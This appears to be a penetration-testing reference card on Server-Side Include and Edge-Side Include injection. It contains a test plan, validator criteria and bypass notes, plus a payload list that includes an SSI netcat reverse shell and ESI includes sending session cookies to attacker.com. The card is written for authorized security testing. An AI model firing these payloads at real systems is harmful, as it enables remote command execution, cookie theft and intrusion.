# Server-Side Includes (SSI) / Edge-Side Includes (ESI) Injection

`pentesting-web/server-side-inclusion-edge-side-inclusion-injection.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/server-side-inclusion-edge-side-inclusion-injection.md)

> Injecting SSI directives into server-rendered HTML yields command execution/file read, while injecting ESI tags into cache-processed content yields XSS, httpOnly-cookie theft, SSRF, open redirect and XXE.

## Fire when you see (fingerprints)
- files with .shtml / .shtm / .stm extensions (SSI enabled)
- response header Surrogate-Control: content="ESI/1.0" (ESI in use)
- caching/CDN layer in front (Varnish, Squid3, Fastly, Akamai, NodeJS esi/nodesi)
- user input reflected into cached HTML before delivery
- Apache httpd serving pages that may evaluate <!--#...--> directives


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *do:* confirm an SSI/ESI processing surface — `.shtml`/`.shtm`/`.stm` served, OR a `Surrogate-Control: content="ESI/1.0"` response header, OR a cache/CDN layer (Varnish/Squid3/Fastly/Akamai/nodesi) in front with your input reflected into cached HTML · *expect:* one of these on the wire · *→* pass: P1 · fail: no include-processing surface, stop · note: ESI can be active with NO `Surrogate-Control` header — rely on blind detection (P2.3).
- [P0.2] pick a controlled param whose value reflects into server-rendered or cache-processed HTML; proxy on; attacker server / Burp Collaborator ready for blind includes. Floor: operator fires; benign commands only.

**P1 · Surface mapping**
- [P1.1] enumerate reflection sinks landing in server-rendered HTML (SSI candidate) vs cache-processed HTML (ESI candidate); also brute the reflecting param with `Auto_Wordlists/wordlists/ssi_esi.txt`. One line per sink.
- [P1.2] fingerprint the engine (`Server`, `Via`, `X-Cache`, `Surrogate-Control`, `.shtml`) and map it to the GoSecure matrix in Notes → which of Includes/Vars/Cookies/Upstream-Headers/Host-Allowlist it supports → this GATES which ESI rungs are viable (cookie theft needs Cookies=Y; SSRF reach limited by Host-Allowlist; Vars enables the XSS-filter bypass).

**P2 · Detection probes**
- [P2.1] *do:* inject `<!--#echo var="DATE_LOCAL" -->` (or `<!--#printenv -->`) · *expect:* a live date / env dump rendered = SSI evaluated · *→* pass: P3 (SSI) · floor: read-only directive.
- [P2.2] *do:* submit `hell<!--esi-->o` · *expect:* renders as `hello` (ESI strips the comment) = ESI processing · *→* pass: P3 (ESI).
- [P2.3] *do:* `<esi:include src=http://<collab>>` · *expect:* inbound hit on your attacker server = ESI include active even without `Surrogate-Control`.
- [P2.4] *trigger:* Akamai suspected · *do:* `<esi:debug/>` · *expect:* ESI debug info in the response = Akamai ESI.

**P3 · Confirmation**
- [P3.1] *do:* baseline (payload echoed as literal text) vs injected — SSI: `<!--#echo ... -->` resolves to a live value; ESI: `hell<!--esi-->o`→`hello` AND the blind include fires on your host · *expect:* unambiguous evaluated-not-rendered-literal on one changed variable · *→* pass: P4.

**P4 · Exploitation ladder** (gate ESI rungs by the P1.2 matrix)
- [P4.1] *do:* SSI file read — `<!--#include virtual="/index.html" -->` (a benign known in-app file) · *expect:* that file's bytes inlined in the response · floor: read a benign in-app file, one-file proof — not a system file on a host you don't own.
- [P4.2] *do:* SSI command exec — `<!--#exec cmd="id" -->` or a unique `echo` marker · *expect:* command output rendered = RCE · floor: STOP at `id`/marker; the reverse-shell one-liner in Payloads is REFERENCE-ONLY, never fire a shell.
- [P4.3] *do:* ESI XSS — `<esi:include src=http://<you>/xss.html>` loads your content into the response · *expect:* your HTML executes in the page origin = reflected/stored XSS.
- [P4.4] *trigger:* matrix shows Cookies=Y (Squid3/Akamai/nodesi-esi) · *do:* ESI cookie theft bypassing httpOnly — `<esi:include src=http://<you>/?c=$(HTTP_COOKIE{'JSESSIONID'})>` (see Payloads) · *expect:* your OWN victim session cookie lands on your host · floor: controlled cookie, one capture, stop.

**P5 · Escalation & chaining**
- [P5.1] SSI → RCE/reverse shell on the web server — REFERENCE-ONLY ladder; benign `id` is the demonstrated ceiling unless the operator explicitly authorizes more.
- [P5.2] ESI → SSRF — `<esi:include src="http://<internal>/">`, subject to the engine host-allowlist (Varnish/Fastly enforce; Squid3/Akamai/nodesi don't) · *expect:* one internal resource fetched · floor: stop at the single-fetch proof, no internal sweeping.
- [P5.3] ESI+XSLT → XXE — `<esi:include src="http://host/poc.xml" dca="xslt" stylesheet="http://host/poc.xsl"/>` with an XSLT `DOCTYPE SYSTEM` entity (Related: xslt-server-side-injection); ESI CRLF/header injection → CVE-2019-2438 (Related). Pivot: engine supports Vars/Upstream-Headers/`request_header`.

**P6 · Validation (8-gate) & evidence**
- [P6.1] if filtered, bypass per Bypasses — `esi:vars`, split tags with `<!--esi-->`, multiple `url_decode` layers (see Payloads). Capture: baseline (directive rendered literal) vs injected (evaluated), the command/file/cookie output, the Collaborator hit for blind include/SSRF, the engine fingerprint, raw req/resp + HAR. Run the 8-gate. Severity = demonstrated ceiling (SSI `id` = RCE/critical; ESI httpOnly cookie theft = high; ESI XSS = per context) — a bare blind-include callback is SSRF-grade, not RCE.

**P7 · Write-back**
- record SSI/ESI confirmed / refuted / blocked-by-control (note the engine and which matrix capabilities were actually enforced vs advertised) + evidence ref to this card and engagement memory; refutations are first-class.


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** a clean-context validator replays baseline (the directive echoed as literal text) vs the one-changed injected directive and observes server-side EVALUATION, not literal rendering — SSI: `<!--#echo var="DATE_LOCAL" -->`/`<!--#printenv -->` resolves to a live value and `<!--#exec cmd="id" -->` returns benign per-OS output; ESI: `hell<!--esi-->o` renders `hello` AND a blind `<esi:include src=http://<collab>>` fires a unique-token OOB hit on the operator collector. The RCE/SSRF/cookie rungs escalate the signal to benign per-OS command output (Linux `uid=`/`gid=`) or a unique-token OOB callback from the target egress — a bare blind-include callback is SSRF-grade reach, never by itself RCE.
- **Success shapes:** SSI — `#echo DATE_LOCAL`→live date, `#printenv`→env dump, `#include virtual="/index.html"`→that in-app file's bytes inlined, `#exec cmd="id"`→`uid=`/`gid=`; ESI — `hell<!--esi-->o`→`hello`, blind include OOB hit, `<esi:debug/>`→Akamai debug info, ESI XSS `<esi:include src=http://<you>/xss.html>`→benign DOM marker executes in the page origin, ESI cookie-theft `$(HTTP_COOKIE{'JSESSIONID'})`→the operator's OWN victim cookie at the collector (only where the GoSecure matrix shows Cookies=Y — Squid3 / Akamai ETS / NodeJS esi), ESI SSRF `<esi:include src="http://<internal>/">`→one internal resource fetched (host-allowlist enforced by Varnish/Fastly, not Squid3/Akamai/nodesi), ESI+XSLT `dca="xslt"`→XXE OOB external-entity callback, ESI CRLF via `request_header` → split response (CVE-2019-2438). A rung the engine's capability matrix gates off (e.g. cookie theft on a Cookies=N engine) is a true negative for that rung only, not for the injection.
- **Benign proof (floor):** operator-fired, benign directives only; SSI file-read on a benign in-app file (one-file proof, never a system file on a host you don't own); `#exec cmd="id"` STOPs at `id`/a unique echo marker — the mkfifo+nc reverse-shell payload is REFERENCE-ONLY, never fire a shell; ESI cookie-theft = the operator's OWN cookie, one capture; ESI SSRF/XXE = single-fetch / one-callback proof, no internal sweeping; the ESI XSS marker is a benign DOM sentinel, not `alert()`.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: SSI `#exec`/`id` = RCE/Critical; ESI httpOnly cookie theft = High; ESI XSS = per context (Medium/High); ESI SSRF = per internal reach; ESI+XSLT→XXE = per file/OOB reach; a bare blind-include callback = SSRF-grade (Medium), not RCE. Engine capability (Cookies/Vars/Host-Allowlist) and the `Surrogate-Control`/`.shtml` fingerprint are precondition, recorded separately from impact.
- **Fallback:** clean deterministic oracle (evaluated-not-literal differential + per-OS command output for SSI exec + unique-token OOB callback for blind include/SSRF/XXE + benign DOM marker for ESI XSS).

**Dedup:** per-input · key = each reflection sink reaching the include processor × the engine (host + route-template + the injected param, SSI vs ESI engine) — each injectable sink is one finding scored at its highest reachable rung, not one per rung (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- SSI: inject <!--#echo var="DATE_LOCAL" --> or <!--#printenv --> and check for evaluated output
- ESI basic: submit hell<!--esi-->o — if reflected as 'hello', ESI is processing
- ESI blind: <esi:include src=http://attacker.com> and watch for inbound request to attacker server
- Akamai: <esi:debug/> returns debug info in response
- brute-force detection wordlist: Auto_Wordlists/wordlists/ssi_esi.txt


## Exploitation
- SSI command exec: <!--#exec cmd="ls" --> ; reverse shell via mkfifo+nc one-liner
- SSI file inclusion: <!--#include virtual="/index.html" --> , <!--#include file=...> , CGI results, <!--#flastmod>
- ESI XSS: <esi:include src=http://attacker.com/xss.html> loads arbitrary content into response
- ESI cookie theft (bypass httpOnly): <esi:include src=http://attacker.com/?c=$(HTTP_COOKIE)> or $(HTTP_COOKIE{'JSESSIONID'})
- ESI reflect httpOnly cookie into page: <!--esi $(HTTP_COOKIE) --> + url_decode reflected XSS
- ESI private local file: <esi:include src="secret.txt"> (not LFI per se)
- ESI CRLF / header injection: <esi:include src="http://x%0d%0aX-Forwarded-For:%20127.0.0.1..."/>
- ESI open redirect: <!--esi $add_header('Location','http://attacker.com') -->
- ESI add response header to enable XSS despite Content-Type: <!--esi/$add_header('Content-Type','text/html')/-->
- ESI add request header: <esi:request_header name="User-Agent" value="12345"/>
- ESI+XSLT=XXE: <esi:include src="http://host/poc.xml" dca="xslt" stylesheet="http://host/poc.xsl"/> with XSLT DOCTYPE SYSTEM entity


## Escalation
- SSI -> RCE/reverse shell on the web server
- ESI -> reflected/stored XSS -> steal httpOnly session cookies (SOP/httpOnly bypass via server-side include)
- ESI -> SSRF (include arbitrary internal URL), subject to host allowlist per engine
- ESI+dca=xslt -> XXE (external entity file read/SSRF)
- ESI CRLF (CVE-2019-2438) via request_header value with embedded newline


## Bypasses
- Bypass client XSS filter with esi:vars: x=<esi:assign name=var1 value="'cript'"/><s<esi:vars name=$(var1)/>>alert()</s<esi:vars name=$(var1)/>>
- Bypass WAF by splitting tags with <!--esi-->: <scr<!--esi-->ipt>aler<!--esi-->t(1)</sc<!--esi-->ript>
- <img+src=x+on<!--esi-->error=ale<!--esi-->rt(1)>
- Multiple url_decode layers to control how many times you URL-encode the payload on the wire


## Payloads
```
<!--#exec cmd="mkfifo /tmp/foo;nc ATT PORT 0</tmp/foo|/bin/bash 1>/tmp/foo;rm /tmp/foo" -->
<esi:include src=http://attacker.com/?cookie=$(HTTP_COOKIE{'JSESSIONID'}) />
<!--esi/$url_decode('"><svg/onload=prompt(1)>')/-->
<esi:include src="http://host/poc.xml" dca="xslt" stylesheet="http://host/poc.xsl" />
<esi:include src="http://anything.com%0d%0aX-Forwarded-For:%20127.0.0.1%0d%0aJunkHeader:%20JunkValue/"/>
```


## Tools
- Auto_Wordlists ssi_esi.txt (brute-force detection list)
- Burp Collaborator / attacker server (blind ESI include confirmation)


## Notes
- GoSecure capability matrix by software — Includes/Vars/Cookies/Upstream-Headers-Required/Host-Allowlist: Squid3 (Y/Y/Y/Y/No), Varnish (Y/N/N/Y/Yes), Fastly (Y/N/N/N/Yes), Akamai ETS (Y/Y/Y/N/No), NodeJS esi (Y/Y/Y/N/No), NodeJS nodesi (Y/N/N/N/Optional)
- Vars support is what enables XSS-filter bypass; Host-Allowlist limits which hosts SSRF can reach
- ESI may be present even without the Surrogate-Control header — use blind detection


## Related
- xslt-server-side-injection-extensible-stylesheet-language-transformations.md
- CVE-2019-2438

